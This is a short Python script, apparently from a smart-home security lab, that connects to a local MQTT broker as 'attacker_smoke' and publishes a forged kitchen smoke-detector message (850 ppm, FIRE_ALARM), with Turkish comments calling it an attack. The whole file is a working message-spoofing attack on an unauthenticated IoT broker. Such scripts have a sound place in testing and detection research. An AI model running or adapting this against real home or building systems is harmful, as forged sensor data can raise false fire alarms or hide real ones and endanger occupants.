import time
import json
import paho.mqtt.client as mqtt

BROKER = "127.0.0.1"
PORT = 1883
TOPIC = "smart_home/kitchen/smoke"

def run_attack():
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="attacker_smoke")
    client.connect(BROKER, PORT, 60)
    
    # 400 ppm limitini aşan tehlikeli sahte duman değeri
    payload = {
        "device_id": "smoke_detector_kitchen",
        "smoke_level": 850,
        "status": "FIRE_ALARM"
    }
    
    print(f"[SALDIRI] Sahte yuksek duman verisi gonderiliyor: {TOPIC}")
    client.publish(TOPIC, json.dumps(payload))
    time.sleep(1)
    client.disconnect()
    print("[SALDIRI] Duman paketi gonderildi.")

if __name__ == "__main__":
    run_attack()